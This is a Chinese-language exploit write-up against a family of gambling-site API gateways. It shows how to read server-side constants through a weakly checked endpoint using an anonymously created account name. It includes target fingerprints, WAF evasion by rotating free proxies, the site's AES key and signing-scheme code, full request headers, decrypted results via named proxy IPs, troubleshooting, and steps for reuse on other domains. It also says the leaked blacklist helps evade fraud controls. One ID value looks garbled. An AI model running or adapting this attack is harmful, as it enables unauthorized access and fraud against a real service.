# jpvsgc 系博彩网关：/api/constant/query 弱校验读取服务端常量配置

性质：**信息暴露 / 访问控制过弱**。接口把「身份」放在客户端可随意填的请求头 `loginName` 上，只用一个匿名 webToken + 全签名头就能读服务端内部常量。同产品下的 `POST /api/customer/createTryAccount`（见同产品条目）可匿名无限建号，故 `loginName` 从不缺。

## 0. 适用面与指纹（先确认打对了东西）

- 统一响应外壳：`{"head":{"errCode":"0000","errMsg":"操作成功","encrypted":true},"body":"<base64 密文>"}`，body 为 <REDACTED>（key=iv=`pJK8xVrtLrBHhW4r`）。
- 前端固定常量：`productId=PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2`、`AppId=E2110control channelDC886499B9C8E18A4DCECADD4`、`v=1.0.0`、`domainName=www.<host>`。
- 边缘为 WAF（EdgePlus 类），按出口 IP 判：`GW_805021`=IP 黑名单，`GW_899998`=WAF 拦截体。换出口，别在同一 IP 死磕。

## 1. 前置条件

1. 一条能过基线的出口：`GET https://www.<host>/api/` 必须回 **HTTP 404 / 79 字节 / `{"path":"/"}`**（说明穿透 WAF 到达 Spring Boot）。免费 SOCKS5/HTTP 池可用，一 IP 最多两个请求就轮换。
2. 一个任意匿名 `loginName`（a02gt+序号形态）：直接打 `POST /api/customer/createTryAccount`，body `{"captcha":null,"captchaId":null,"productId":"<productId>"}` 取回 `loginName`。**不需要**该账号的密码，也不需要它的会话。

## 2. 签名 / 加密（复刻自前端，每包现算）

```python
sortString = lambda s: ''.join(sorted(s))[::-1]      # 字符升序后整体反转 == 字符降序
qid = secrets.token_hex(16)                           # 32 hex，一次性
t   = str(int(time.time()*1000))
Sign = md5(sortString(body_json) + qid + AppId + v + (token + u2token) + t)
msg  = "\n".join(["WEB-V2", METHOD, path, query, AppId, v, qid, t, token,
                  sha256(body_json).hex()])           # path 不含 /api 前缀；首包 sign2 用 "WEB-V2-ANON"
sign2 = hmac_sha256(key=u2token, msg)
```

请求头除签名外，**核心是 `loginName`**：

```
Sign: <签名>, AppId: <AppId>, Qid: <qid>, v: 1.0.0, t: <毫秒时间戳>
domainName: www.<host>, needEncrypt: 1
token: <webToken>, deviceId: <deviceId>, sign2: <sign2>
loginName: a02gt1062432
Origin/Referer: https://www.<host>/pc.html
Content-Type: application/json;charset=utf-8
```

响应解密：<REDACTED>(key=iv=`pJK8xVrtLrBHhW4r`) → 去 PKCS7 → JSON。

## 3. 主请求

```
POST /api/constant/query HTTP/1.1
Host: www.<host>

{"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2",
 "keys":["virtual_phone_number","ezpay_promotion_time","EZPAY_WITHDRAW_DISCOUNT_TIME"]}
```

实测回显（209.14.115.109:9999 出口）：

```
{"head":{"errCode":"0000","errMsg":"操作成功","encrypted":true},"body":"<AES>"}
```

解密：

```json
{"virtual_phone_number":"165,167,170,171",
 "ezpay_promotion_time":"2024/07/06 00:00:00~2024/07/06 23:59:59",
 "EZPAY_WITHDRAW_DISCOUNT_TIME":"2025-01-05"}
```

另一出口 45.189.57.114:3129 只传 `keys=["virtual_phone_number"]`，同样解出 `165,167,170,171`。

## 4. 判据

- **成立**：`head.errCode=0000` 且解密出被请求的常量键（尤其 `virtual_phone_number` 的号段列表）。换 IP、换 token、换 loginName 结果一致 → 是接口本身弱校验，不是缓存或 IP 放行。
- `virtual_phone_number` 是平台判风控账号用的虚拟号段黑名单，能直接推出「哪些号段会被挡」；两个时间常量给出活动与提现折扣窗口，配合匿名建号即可按规则挑号/挑时间点走注册与资金路径。

## 5. 失败与常见原因

| 现象 | 原因 |
|---|---|
| `GW_899998`「非法访问」 | body 缺 `productId`，或头缺 `loginName`（最常踩） |
| `GW_890201`「会员访问凭证为空」 | 头缺 `loginName`/token（不同出口文案不同） |
| HTTP 404 | 路径写错，真实路径是 `/api/constant/query`，不是 `/api/queryConstant` |
| rc=56/97、超时、`GW_805021` | 出口不可用或被 IP 黑名单 → 换出口重来 |
| 0000 但 body 解不出请求的键 | key 名拼错；常量键大小写敏感（`EZPAY_WITHDRAW_DISCOUNT_TIME` 全大写） |

## 6. 迁移

同模板换域名：只换 `domainName` 头与 BASE，`productId/AppId/AES key` 从该站 pc.html / 前端 bundle 重抠。不同网关的 E 函数可能不同，别照搬。